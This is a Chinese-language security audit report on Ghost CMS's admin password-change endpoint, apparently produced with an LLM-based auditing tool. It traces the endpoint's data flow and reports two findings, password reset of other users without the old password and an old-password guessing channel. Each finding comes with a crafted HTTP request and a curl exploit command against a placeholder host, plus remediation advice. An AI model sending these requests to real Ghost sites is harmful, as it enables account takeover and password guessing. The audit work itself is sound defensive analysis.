# 接口审计报告

## 1. 审计入口
- 审计函数：`api.users.changePassword`
- 路由/URL：`PUT /ghost/api/admin/users/password`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L100)
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | integration token 会被拒绝 |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| Body | `password[0].user_id` | JSON Body | string | 是 | 目标用户 |
| Body | `password[0].oldPassword` | JSON Body | string | 是 | 当前登录用户改密时需要 |
| Body | `password[0].newPassword` | JSON Body | string | 是 | 新密码 |
| Body | `password[0].ne2Password` | JSON Body | string | 是 | 确认密码 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L100) 注册为 `PUT /ghost/api/admin/users/password`。
2. 控制器 [users.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/users.js#L185)：
   - 要求 `newPassword`、`ne2Password`、`user_id`
   - 权限声明为 `docName:'user', method:'edit'`，标识符来自 `frame.data.password[0].user_id`
3. `query(frame)` 把当前 session id 写入 `frame.options.skipSessionID`，再调用 `models.User.changePassword(...)`。
4. `User.changePassword()` 位于 [user.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/user.js#L1050)：
   - 读取目标 user 并加载其 sessions
   - 若 `user_id === options.context.user`，则校验 `oldPassword`
   - 否则不要求旧密码
   - 保存新密码
   - 销毁除当前 session 外的所有其他 sessions
5. `isPasswordCorrect()` 对错误旧密码返回固定 `PASSWORD_INCORRECT`，见 [user.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/user.js#L1024)。

## 4. 漏洞列表

### 漏洞 1: 具备 `user.edit` 权限的他人改密不要求旧密码
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `changePassword()` 只在“修改自己的密码”时校验 `oldPassword`。如果某个调用者因角色设计拥有对其他用户的 `user.edit` 权限，那么其可以直接为目标用户重置密码而无需知道旧密码。这可能是部分后台管理的预期能力，但从纯改密接口设计看，风险较高。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/users/password`
  -> `permissions {docName:'user', method:'edit', identifier:user_id}`
  -> `User.changePassword`
  -> `isLoggedInUser === false`
  -> 跳过 `oldPassword` 校验
  -> 保存新密码并清理其他会话
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/users/password HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=<valid-high-priv-session>
Content-Type: application/json

{
  "password": [
    {
      "user_id": "<target-user-id>",
      "newPassword": "NewStrongPassw0rd!",
      "ne2Password": "NewStrongPassw0rd!"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -X PUT \
  -H 'Cookie: ghost-admin-api-session=<valid-high-priv-session>' \
  -H 'Content-Type: application/json' \
  --data '{"password":[{"user_id":"<target-user-id>","newPassword":"NewStrongPassw0rd!","ne2Password":"NewStrongPassw0rd!"}]}' \
  'https://target/ghost/api/admin/users/password'
```
- 影响：
  可直接重置目标后台用户口令并踢掉其其他会话。
- 利用前提：
  需要持有能够编辑目标用户的后台身份。
- 现有防护：
  权限系统；integration token 拒绝。
- 修复建议：
  将“自助改密”和“管理员重置他人密码”拆分为不同接口与审计路径。

### 漏洞 2: 错误旧密码响应可被用于在线密码试探
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  当用户给自己的账号改密时，错误旧密码会返回明确的 `PASSWORD_INCORRECT`。在缺少专门限速的情况下，这为已登录会话提供了一个在线密码试探通道。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/users/password`
  -> `User.changePassword`
  -> `isPasswordCorrect`
  -> 失败时返回 `PASSWORD_INCORRECT`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/users/password HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=<valid-session>
Content-Type: application/json

{
  "password": [
    {
      "user_id": "<self-user-id>",
      "oldPassword": "wrong",
      "newPassword": "NewStrongPassw0rd!",
      "ne2Password": "NewStrongPassw0rd!"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -X PUT \
  -H 'Cookie: ghost-admin-api-session=<valid-session>' \
  -H 'Content-Type: application/json' \
  --data '{"password":[{"user_id":"<self-user-id>","oldPassword":"wrong","newPassword":"NewStrongPassw0rd!","ne2Password":"NewStrongPassw0rd!"}]}' \
  'https://target/ghost/api/admin/users/password'
```
- 影响：
  为已登录会话提供明确的旧密码猜测反馈。
- 利用前提：
  需要已登录后台会话。
- 现有防护：
  后台鉴权。
- 修复建议：
  为改密接口增加专门限速，并考虑返回更泛化错误。

## 5. 待验证点
- 需要确认 `ne2Password` 是否在输入 validator 层被强制与 `newPassword` 相等。
- 需要确认哪些角色实际拥有对他人的 `user.edit` 能力。

## 6. 结论
这个接口最值得关注的是“他人改密不要求旧密码”的设计边界，其次是明确错误响应导致的在线试探面。
